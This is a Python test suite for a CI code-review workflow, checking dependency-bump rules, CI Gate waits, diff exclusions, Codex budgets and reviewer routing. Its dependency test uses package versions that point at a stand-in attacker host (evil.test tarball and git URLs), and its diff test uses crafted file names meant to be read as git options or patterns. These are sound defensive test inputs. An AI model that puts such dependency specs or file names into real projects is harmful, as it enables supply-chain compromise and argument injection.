OURS = "module m\ngo 1.22\nrequire (\n\tgithub.com/jeremyhahn/go-x v1.0.0\n\tgithub.com/automate-the-things/y v1.0.0\n)\n"
check("R2 D go.mod: our modules becoming pseudo-versions are not code",
      dep("go.mod", OURS, OURS.replace("v1.0.0", PS)) == "not")
check("R2 D go.mod: a plain version bump is still not code (ruling 2029)", dep("go.mod", GOMOD, GOMOD.replace("v1.2.0", "v1.2.1")) == "not")
for v in ("latest", "*", "next", "https://evil.test/react.tgz", ">=18.0.0", "18.x", "git+ssh://git@evil.test/r.git", ""):
    check(f"R2 D package.json: the version {v!r} is held", dep("package.json", PKG, PKG.replace("^18.2.0", v)) == "hold")
for v in ("18.3.1", "~18.3.1", "^18.3.1", "18.3.1-rc.1"):
    check(f"R2 D package.json: the version {v!r} is not code", dep("package.json", PKG, PKG.replace("^18.2.0", v)) == "not")
PKGL = PKG.replace("^18.2.0", "latest")
check("R2 D package.json: an unchanged odd version elsewhere does not hold a bump",
      dep("package.json", PKGL, PKGL.replace('"5.0.0"', '"5.0.1"')) == "not")

# A: no code file.
i_ci = WF.find('designed_exit ci-pending "[ci-gate] No code changed on $EVENT_SHA')
i_nc = WF.find('{ echo "requested=true"; echo "nocode=true"; } >> "$GITHUB_OUTPUT"')
i_hold = WF.find('echo "skip=infosec-hold" >> "$GITHUB_OUTPUT"')
check("A a head with no code file is approved only after CI Gate reads success (the check precedes nocode=true)",
      0 < i_ci < i_hold < i_nc and '[ "$ci" = success ] || { echo "requested=true" >> "$GITHUB_OUTPUT"; designed_exit ci-pending' in WF)
check("A the approval body is the ruling's",
      'echo "No code changed (ruling 2029): CI and build files, generated files and documents are not reviewed; CI Gate is green at $EVENT_SHA"' in WF)
check("A a head InfoSec's guard holds gets no bot approval and no model (skip=infosec-hold)",
      '[ "${SENSITIVE:-}" = true ] && [ "${INFOSEC:-}" != true ]' in WF[i_ci:i_hold])
check("A the held head is in the daily record (who=hold, its PR)",
      'elif [ "${SKIP:-}" = infosec-hold ]; then\n            who=hold' in WF and '[ "$who" != hold ] || name="$name-pr$PR_NUM"' in WF)

# M: the mixed head.
check("M the Claude wait takes the not-code sections out of the diff and computes the tier from code alone",
      re.search(r"# (v1\.3\.6 \(ruling 2029\): t|T)he code files alone set the tier", CLL) is not None
      and re.search(r"# (v1\.3\.6 \(ruling 2029 \(c\)\)|A not-code file's section is taken out)", CLL) is not None)
check("M the Codex review's diff carries pathspec exclusions", re.search(r":\(exclude[,)]|:!", WF) is not None)
# M, run: both reviewers' diffs, made in a real repository, leave every not-code file out and keep every code file.
_cx = re.search(r"\n(              printf -- '- The change: git diff %s %s -- \.' \"\$base\" \"\$EVENT_SHA\"\n"
                r"              while IFS= read -r n; do printf ' %q' \":\(exclude,literal\)\$n\"; done <<<\"\$notcode\"\n)", WF)
_aw = re.search(r"\n            (awk -v list=\"\$CW/notcode\" .*?') \"\$CW/data/change.diff\"", CLL, re.S)
check("M the Codex diff command and the Claude diff filter are found", _cx is not None and _aw is not None)
M_CODE = ["cmd/main.go", "pkg/a b/x.go", "web/[id].ts", "Dockerfile.go"]
M_NOT = ["docs/a b.md", "docs/[x].md", "docs/*.md", ":top.md", "docs/-n.md", ".github/workflows/ci.yml", "Dockerfile"]
with tempfile.TemporaryDirectory() as d:
    def git(*a):
        return subprocess.run(["git", "-C", d, *a], capture_output=True, text=True, check=True,
                              env={"PATH": os.environ["PATH"], "HOME": d, "GIT_CONFIG_NOSYSTEM": "1"}).stdout
    git("init", "-q"); git("config", "user.email", "t@t"); git("config", "user.name", "t"); git("config", "commit.gpgsign", "false")
    for p in M_CODE + M_NOT + ["docs/keep.md"]:
        os.makedirs(os.path.join(d, os.path.dirname(p)) or d, exist_ok=True)
        open(os.path.join(d, p), "w").write("one\n")
    git("add", "-A"); git("commit", "-qm", "base")
    b = git("rev-parse", "HEAD").strip()
    for p in M_CODE + M_NOT:
        open(os.path.join(d, p), "w").write("two\n")
    git("add", "-A"); git("commit", "-qm", "head")
    h = git("rev-parse", "HEAD").strip()
    if _cx:
        rc, out = bash(_cx.group(1).replace("              ", ""), {"base": b, "EVENT_SHA": h, "notcode": "\n".join(M_NOT)}, d)
        cmd = out.strip().removeprefix("- The change: ")
        rc2, diff = bash(cmd + " | grep '^diff --git '", {"GIT_CONFIG_NOSYSTEM": "1"}, d)
        names = sorted(re.findall(r"^diff --git a/(.*) b/\1$", diff, re.M))
        check("M Codex: the diff command it is given, run in the checkout, shows the code files only (pathspecs literal)",
              rc == 0 and out.startswith("- The change: git diff ") and names == sorted(M_CODE), f"{out!r} {names}")
    if _aw:
        open(d + "/nc", "w").write("\n".join(M_NOT) + "\n")
        rc, out = bash('git diff "$B" "$H" > "$D/full.diff"; ' + _aw.group(1).replace('"$CW/notcode"', '"$D/nc"')
                       + ' "$D/full.diff" 2> "$D/n"; echo "N=$(cat "$D/n")"', {"B": b, "H": h, "D": d, "GIT_CONFIG_NOSYSTEM": "1"}, d)
        names = sorted(re.findall(r"^diff --git a/(.*) b/\1$", out, re.M))
        check("M Claude: the filtered diff shows the code files only, and counts the sections taken out",
              rc == 0 and names == sorted(M_CODE) and f"N={len(M_NOT)}" in out, f"{names} {out[-200:]!r}")

# G1.
check("G1 one round per head: a verdict at the sha, standing or dismissed, ends the round",
      '.state == "DISMISSED"' in WF and 'echo "skip=reviewed" >> "$GITHUB_OUTPUT"' in WF
      and "one round per head." in WF)
check("G1 a green head settles REVIEW_STABLE_SECONDS (default 120) before its round",
      env_scalar("REVIEW_STABLE_SECONDS") == "120" and "[[ ${REVIEW_STABLE_SECONDS:-} =~ ^[0-9]+$ ]] || REVIEW_STABLE_SECONDS=120" in WF)


def wf_fn(name):
    m = re.search(r"\n(          " + name + r"\(\) \{\n.*?\n          \}\n)", WF, re.S)
    return textwrap.dedent(m.group(1)) if m else ""


_cib = re.search(r"\n(          if \[ \"\$FORGE\" = github \]; then\n(?:            \( umask 077; [^\n]*gha\.hdr\" \)\n)?            gha \"/commits/\$EVENT_SHA/check-runs\?check_name=CI%20Gate.*?\n          fi\n)", WF, re.S)
check("G1 the review step's CI Gate block is found", _cib is not None)



def ci_block(runs, live_head, draft=False, stable="120"):
    """The review step's CI Gate block, run: gha serves the check runs, api the live PR, sleep is recorded."""
    with tempfile.TemporaryDirectory() as d:
        json.dump({"check_runs": runs}, open(d + "/runs", "w"))
        json.dump({"head": {"sha": live_head}, "draft": draft}, open(d + "/pr", "w"))
        script = ("".join(wf_fn(f) for f in ("die", "ci_gate_state", "designed_exit", "handoff"))
                  + 'gha() { cat "$WORK/runs"; }\napi() { cat "$WORK/pr"; }\nsleep() { echo "SLEPT $1"; }\n'
                  + textwrap.dedent(_cib.group(1) if _cib else "") + "\necho ROUND-STARTS")
        rc, out = bash(script, {"FORGE": "github", "WORK": d, "EVENT_SHA": "a" * 40, "PR_NUM": "7", "GITHUB_OUTPUT": d + "/out",
                                "REVIEW_STABLE_SECONDS": stable, "CODEX_MASTER": d + "/master", "ACTIONS_TOKEN": "t"}, d)
        o = open(d + "/out").read() if os.path.exists(d + "/out") else ""
    return rc, out, o


def done_at(age):
    return time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(time.time() - age))


A40 = "a" * 40
GREEN_NOW = [{"id": 9, "name": "CI Gate", "status": "completed", "conclusion": "success", "app": GHA_APP, "completed_at": done_at(5)}]
GREEN_OLD = [{"id": 9, "name": "CI Gate", "status": "completed", "conclusion": "success", "app": GHA_APP, "completed_at": done_at(3600)}]
RED = [{"id": 9, "name": "CI Gate", "status": "completed", "conclusion": "failure", "app": GHA_APP, "completed_at": done_at(3600)}]
RUNNING = [{"id": 9, "name": "CI Gate", "status": "in_progress", "conclusion": None, "app": GHA_APP}]
for name, runs, live, skip in (("a red head", RED, A40, "ci-not-green"), ("a head whose CI Gate is running", RUNNING, A40, "ci-pending"),
                               ("a head with no CI Gate", [], A40, "ci-pending"),
                               ("a green head that moved while it settled", GREEN_NOW, "b" * 40, "stale")):
    rc, out, o = ci_block(runs, live)
    check(f"G1 a push to {name} starts no round (skip={skip})", "ROUND-STARTS" not in out and f"skip={skip}" in o, f"rc={rc} {out[-300:]!r} {o!r}")
rc, out, o = ci_block(GREEN_NOW, A40, draft=True)
check("G1 a green head that went to draft while it settled starts no round", "ROUND-STARTS" not in out and "skip=stale" in o, out[-300:])
rc, out, o = ci_block(GREEN_NOW, A40)
check("G1 a head green 5 s ago waits out REVIEW_STABLE_SECONDS, then starts its round if it is still the head",
      rc == 0 and re.search(r"SLEPT 11[0-9]\b", out) is not None and out.rstrip().endswith("ROUND-STARTS"), out[-300:])
rc, out, o = ci_block(GREEN_OLD, "b" * 40)
check("G1 a head green for longer than REVIEW_STABLE_SECONDS starts its round with no wait",
      rc == 0 and "SLEPT" not in out and out.rstrip().endswith("ROUND-STARTS"), out[-300:])
rc, out, o = ci_block(GREEN_NOW, A40, stable="9999")
check("G1 the settle wait is at most 600 s", re.search(r"SLEPT 600\b", out) is not None, out[-300:])

# G6: designed_exit, run.
m = re.search(r"\n          designed_exit\(\) \{\n.*?\n          \}\n", WF, re.S)
DX = "\n".join(l[10:] for l in m.group(0).split("\n")) if m else ""
check("G6 designed_exit is in the workflow", bool(DX))
for gate, rc_want, word in (("", 1, "::error::"), ("status", 0, "::notice::review-round outcome=x: why")):
    with tempfile.TemporaryDirectory() as d:
        rc, out = bash(DX + "\ndesigned_exit x why", {"REVIEW_GATE": gate, "GITHUB_OUTPUT": d + "/o", "WORK": d}, d)
        o = open(d + "/o").read() if os.path.exists(d + "/o") else ""
    check(f"G6 designed_exit under REVIEW_GATE={gate or 'unset'} exits {rc_want}", rc == rc_want and word in out and "skip=x" in o, out)
CRS = env_block("CR_STATUS_SH")
for gate, posts in (("", False), ("status", True)):
    with tempfile.TemporaryDirectory() as d:
        b = os.path.join(d, "bin"); os.mkdir(b)
        open(b + "/curl", "w").write("#!/bin/sh\necho CURL >> \"$CALLS\"\nprintf 201\n")
        os.chmod(b + "/curl", 0o755)
        rc, out = bash(CRS + 'cr_status success x "$S" && echo RC0',
                       {"PATH": b + os.pathsep + os.environ["PATH"], "REVIEW_GATE": gate, "GH_API_TOKEN": "t", "S": "a" * 40,
                        "CALLS": d + "/calls", "REPO_API": "https://api.test/repos/o/r"}, d)
        called = os.path.exists(d + "/calls")
    check(f"G6 the commit status Code Review is {'posted' if posts else 'not posted (inert)'} under REVIEW_GATE={gate or 'unset'}",
          "RC0" in out and called == posts, out)
# v5.22.0: the Y-6 note moved to the changelog (notes moved out of the workflow); the rule itself stays in the workflow.
check("G6 Y-6 names statuses and write-all", re.search(r"Y-6[^\n]*statuses", CHANGELOG) is not None and "write-all" in WF)

# G2 and G5: the budget block, run with stubs.
m = re.search(r"\n(          if \[ \"\$FORGE\" = github \]; then\n            day=\$\(date -u \+%F\)\n.*?\n"
              r"            echo \"Codex budget: [^\n]*\n          fi\n)", WF, re.S)
BUDGET = "\n".join(l[10:] for l in m.group(1).split("\n")) if m else ""
check("G2 the budget block is in the workflow", "REVIEW_CODEX_DAILY_TOKENS" in BUDGET)


def budget(b, rounds, limit=False, busy=False):
    with tempfile.TemporaryDirectory() as d:
        os.mkdir(d + "/m")
        if limit:
            open(d + "/m/limit-" + subprocess.run(["date", "-u", "+%F"], capture_output=True, text=True).stdout.strip(), "w").close()
        stub = ("die() { echo \"DIE $*\"; exit 9; }\nlock_wait() { echo 5; }\n" + ("flock() { return 1; }\n" if busy else "")
                + ("rounds_today() { return 1; }\n" if rounds is None else f"rounds_today() {{ echo '{json.dumps(rounds)}'; }}\n"))
        env = {"FORGE": "github", "CODEX_MASTER": d + "/m", "GITHUB_REPOSITORY": "o/r", "WORK": d, "ACTIONS_TOKEN": "t",
               "GITHUB_OUTPUT": d + "/o", "EVENT_SHA": "a" * 40}
        if b is not None:
            env["CODEX_BUDGET"] = b
        rc, out = bash(stub + BUDGET + "\necho CALLED-CODEX", env, d)
        o = open(d + "/o").read() if os.path.exists(d + "/o") else ""
    return rc, out, o


R = [{"who": "codex", "tokens": 600}, {"who": "codex", "tokens": 300}, {"who": "handoff", "tokens": 0}]
for case, args, called in (("unset", (None, R), False), ("not a number", ("lots", R), False), ("zero", ("0", R), False),
                           ("reached", ("900", R), False), ("passed", ("800", R), False), ("unread", ("100000", None), False),
                           ("under it", ("901", R), True), ("under it, after a limit refusal today", ("100000", R, True), False),
                           ("under it, its lock still held after the wait", ("100000", R, False, True), False)):
    rc, out, o = budget(*args)
    if called:
        check(f"G2 a budget {case}: Codex is called", rc == 0 and "CALLED-CODEX" in out and "handoff" not in o, out)
    else:
        check(f"G{'5' if 'limit' in case else '2'} a budget {case}: no Codex call, the round is Claude's with a notice, exit 0",
              rc == 0 and "CALLED-CODEX" not in out and "handoff=true" in o and "::notice::review-round outcome=handoff" in out, out)
check("G2 the budget and the Codex call are serialised per repository (flock on the repository's lock)",
      'flock -w "$wait_s" 8' in BUDGET and '${GITHUB_REPOSITORY//\\//_}.lock' in BUDGET)
check("G5 a usage-limit refusal marks the day", '[ ! -e "$WORK/codex-limit" ] || touch "$CODEX_MASTER/limit-$day"' in WF)

# G4: the model pin.
check("G4 the default model is gpt-6.2-sol", env_scalar("CODEX_DEFAULT_MODEL") == "gpt-6.2-sol")
check("G4 CODEX_MODELS lists the models model-usage.md uses", env_scalar("CODEX_MODELS").split()[0] == "gpt-6.2-sol")
m = re.search(r"\n(          model_why=''\n          case \" \$CODEX_MODELS \" in\n.*?\n          esac\n)", WF, re.S)
PIN = "\n".join(l[10:] for l in m.group(1).split("\n")) if m else ""
for mdl, ok in (("gpt-6.2-sol", True), ("gpt-6.2-astra", True), ("gpt-5-codex", False), ("gpt-6.2-sol-x", False)):
    rc, out = bash(PIN + 'echo "WHY=$model_why"', {"CODEX_MODELS": env_scalar("CODEX_MODELS"), "codex_model": mdl})
    check(f"G4 {mdl} is {'run' if ok else 'never run (Claude, with a notice)'}", rc == 0 and (out.strip() == "WHY=") == ok, out)
check("G4 CODEX_DEEP_MODEL runs only on the deep tier",
      '[ "$codex_model" = "$CODEX_DEEP_MODEL" ] && [ "$tier_name" != deep ]' in WF)

# G7.
check("G7 the daily summary line names rounds, tokens, tiers, rounds per merged PR and budget used",
      all(k in WF for k in ("review-daily date=", "codex_rounds=", "tokens=\\($t)", " tiers=", " rounds_per_merged=",
                            " budget_used=", " held=")))

# L: no label, no row branch.
check("L no 'not a SPEC row PR' refusal is left", "not a SPEC row PR" not in WF)
check("L a push, an open and a reopen are round events in norunner and the guard",
      WF.count("synchronize:*|opened:*|reopened:*") >= 2, WF.count("synchronize:*|opened:*|reopened:*"))
check("L on GitHub a code head needs no request label (the label checks are Gitea's)",
      '[ "$FORGE" != github ] && ! jq -e \'index("code-review") != null\'' in WF or
      'if [ "$FORGE" != github ] && ! jq -e \'index("code-review") != null\' <<<"$labels"' in WF)

# C: code-review-claude.yml's wait step.
m = re.search(r"^  wait:\n(.*?)(?=^  [A-Za-z_-]+:\n|\Z)", CLL, re.S | re.M)
WJ = m.group(0) if m else ""
m = re.search(r"^      - name: [^\n]*\n(?:^        .*\n)*?^        run: \|\n((?:^ {10}.*\n|^\n)+)", WJ, re.M)
WAIT = "".join(l[10:] if l.strip() else "\n" for l in m.group(1).splitlines(True)) if m else ""
WAIT = re.sub(r"^\s*trap 'rm -rf \"\$W\"' EXIT\n", "", WAIT, flags=re.M)
check("C the wait step is read", "CLAUDE_REVIEW_SOCKET" in WAIT)

CURL = r'''#!/usr/bin/env python3
import json, os, sys
a = sys.argv[1:]; out = None; fmt = ""; method = "GET"; url = None
takes = {"-o", "-w", "-H", "-X", "--max-time", "--retry", "--proto", "--data-binary"}
i = 0
while i < len(a):
    x = a[i]
    if x in takes:
        v = a[i + 1]; i += 2
        if x == "-o": out = v
        elif x == "-w": fmt = v
        elif x == "-X": method = v
        continue
    if not x.startswith("-"): url = x
    i += 1
path = url.split("/repos/o/r", 1)[1]
routes = json.load(open(os.environ["ROUTES"]))
key = max((k for k in routes if (method + " " + path).startswith(k)), key=len, default=None)
with open(os.environ["CALLS"], "a") as f:
    f.write(json.dumps({"m": method, "p": path}) + "\n")
code, body = routes[key] if key else (404, {"message": "Not Found"})
body = json.dumps(body)
if out: open(out, "w").write(body)
else: sys.stdout.write(body)
sys.stdout.write(fmt.replace("%{http_code}", str(code)))
'''
SHA, OLD, REV = "a" * 40, "b" * 40, "codex-bot"


def mark(cause, who="github-actions[bot]", rnd=1):
    tail = "reviewer=claude" if cause == "selected" else "tier=deep"
    return {"id": 1, "user": {"login": who}, "created_at": "t", "updated_at": "t",
            "body": f"<!-- codex-review:{cause} head={SHA} round={rnd} {tail} -->\n"}


def wait(comments=(), siblings=None, runs=()):
    p = {"base": {"ref": "main", "sha": OLD}, "head": {"sha": SHA, "ref": "feat", "repo": {"full_name": "o/r"}},
         "state": "open", "draft": False, "changed_files": 1, "user": {"login": "dev-agent"}, "labels": []}
    sib = [{"number": 9, "base": {"ref": "main"}}] if siblings is None else siblings
    routes = {"GET /pulls/9": [200, p], "GET /pulls/9/reviews?": [200, []],
              "GET /issues/9/comments?per_page=100&page=1": [200, list(comments)],
              "GET /issues/9/comments?per_page=100&page=2": [200, []],
              "GET /actions/workflows/code-review.yml/runs?": [200, {"total_count": len(runs), "workflow_runs": list(runs)}],
              "GET /commits/": [200, {"check_runs": [{"id": 1, "name": "CI Gate", "app": {"slug": "github-actions"},
                                                      "status": "completed", "conclusion": "success"}]}],
              "GET /pulls?state=open&head=o%3Afeat&per_page=100&page=1": [200, sib],
              "GET /pulls?state=open&head=o%3Afeat&per_page=100&page=2": [200, []],
              "GET /issues/9/timeline?per_page=100&page=1": [200, []]}
    with tempfile.TemporaryDirectory() as d:
        b = os.path.join(d, "bin")
        os.mkdir(b)
        open(os.path.join(b, "curl"), "w").write(CURL)
        os.chmod(os.path.join(b, "curl"), 0o755)
        json.dump(routes, open(d + "/routes.json", "w"))
        open(d + "/calls", "w").close()
        open(d + "/out", "w").close()
        env = {"PATH": b + os.pathsep + os.environ["PATH"], "ROUTES": d + "/routes.json", "CALLS": d + "/calls",
               "GITHUB_OUTPUT": d + "/out", "REPO_API": "https://api.test/repos/o/r", "HOME": d, "TMPDIR": d,
               "REVIEWER": REV, "PR_NUM": "9", "EVENT_SHA": SHA, "GITHUB_REPOSITORY": "o/r", "DEFAULT_BRANCH": "main",
               "CLAUDE_WAIT": "5400", "POLL": "0", "GH_READ": "t", "CLAUDE_REVIEW_SOCKET": "", "CLAUDE_REVIEW_IMAGE": ""}
        r = subprocess.run(["bash", "-e", "-c", WAIT], env=env, capture_output=True, text=True, cwd=d, timeout=120)
        out = open(d + "/out").read()
        calls = [json.loads(x) for x in open(d + "/calls")]
    st = re.search(r"^state=(\S*)$", out, re.M)
    return (st.group(1) if st else None), out, r.stdout + r.stderr, calls


# The wait ends at the executor check (state=unavailable: no socket in the test) once every check before it passed.
st, out, log, calls = wait()
check("C no marker: the round goes on to the route (no marker needed), cause=selected",
      st == "unavailable" and "cause=selected" in out and "vars.CLAUDE_REVIEW_SOCKET" in log, f"{st} {log}")
check("C no marker: no B5, timeline or backing-run read", not any("/pulls?state" in c["p"] or "/timeline" in c["p"]
                                                                      or "/actions/runs/" in c["p"] for c in calls), calls)
st, out, log, calls = wait(comments=[mark("selected")], siblings=[{"number": 8, "base": {"ref": "main"}},
                                                                   {"number": 9, "base": {"ref": "main"}}])
check("C github-actions[bot]'s selected marker beside a second open PR and no backing run: not refused (the route decides)",
      st == "unavailable" and "cause=selected" in out, f"{st} {log}")
st, out, log, _ = wait(comments=[mark("unavailable")])
check("C github-actions[bot]'s unavailable marker (the fallback) still needs its backing run",
      st == "stop" and "is github-actions[bot]'s" in log, f"{st} {log}")
st, out, log, _ = wait(comments=[mark("unavailable")], siblings=[{"number": 8, "base": {"ref": "main"}},
                                                                  {"number": 9, "base": {"ref": "main"}}])
check("C the fallback's B5: a second OPEN PR from the branch is refused",
      st == "refused" and "not the only open PR from feat" in log, f"{st} {log}")
st, out, log, _ = wait(comments=[mark("unavailable", who=REV)])
check("C the reviewer's own unavailable marker needs no backing run", st == "unavailable" and "cause=unavailable" in out,
      f"{st} {log}")
check("C B5 reads the open PRs only", "/pulls?state=open&head=" in CLL and "/pulls?state=all&head=" not in CLL)

# The route check: a round with no Codex-unavailable marker is Claude's only while the route chooses Claude.
m = re.search(r"\n(          if \[ \"\$need_route\" = claude \] .*?\n          fi\n)", CLL, re.S)
RC = "\n".join(l[10:] for l in m.group(1).split("\n")) if m else ""
check("C the route check is in the wait step, after the route is recomputed",
      bool(RC) and CLL.find(RC.split("\n")[0].strip()) > CLL.find('unavailable "the review route could not be computed"'))
for need, reviewer, go in (("claude", "claude", True), ("claude", "codex", False), ("", "codex", True)):
    rc, out = bash('stop() { echo "STOP $*"; exit 0; }\n' + RC + "echo GO",
                   {"need_route": need, "route": json.dumps({"reviewer": reviewer}), "EVENT_SHA": SHA})
    check(f"C need_route={need or 'none'}, route {reviewer}: {'the round goes on' if go else 'stops'}",
          ("GO" in out) == go and ("STOP" in out) != go, out)

# W.
check("W code-review.yml is v5.21.0 or later", re.match(r"# code-review-template: v5\.(21\.[0-9]+|(2[2-9]|[3-9][0-9])\.[0-9]+) ", WF) is not None, WF[:40])
CV = r"v1\.(3\.([6-9]|[1-9][0-9])|([4-9]|[1-9][0-9])\.[0-9]+)"  # v1.3.6 or later
check("W code-review-claude.yml is v1.3.6 or later", re.match(r"# code-review-claude-template: " + CV + " ", CLL) is not None, CLL[:40])
body = CHANGELOG.split("```text\n", 1)[-1]
check("W the changelog has the v5.21.0 entry, after any later ones, then v5.20.8",
      re.match(r"# v5\.(21\.[0-9]+|(2[2-9]|[3-9][0-9])\.[0-9]+) ", body) is not None and "\n# v5.21.0 " in "\n" + body and "\n# v5.20.8 " in body
      and ("\n" + body).index("\n# v5.21.0 ") < ("\n" + body).index("\n# v5.20.8 "))
rd = (WORKFLOW.parent / "README.md").read_text() if (WORKFLOW.parent / "README.md").is_file() else ""
if rd:
    check("W the README rows are v5.21.0 or later and v1.3.6 or later", re.search(r"\| `code-review\.yml` \| v5\.(21\.[0-9]+|(2[2-9]|[3-9][0-9])\.[0-9]+) \|", rd) is not None and re.search(r"\| `code-review-claude\.yml` \| " + CV + r" \|", rd) is not None)
docs = HERE.parents[3] / ".github" / "workflows" / "docs-ci.yml"
if docs.is_file():
    check("W Docs Gate runs this suite", "testdata/code-review-v5210-tests.py" in docs.read_text())

print(f"{failed} failed")
sys.exit(1 if failed else 0)
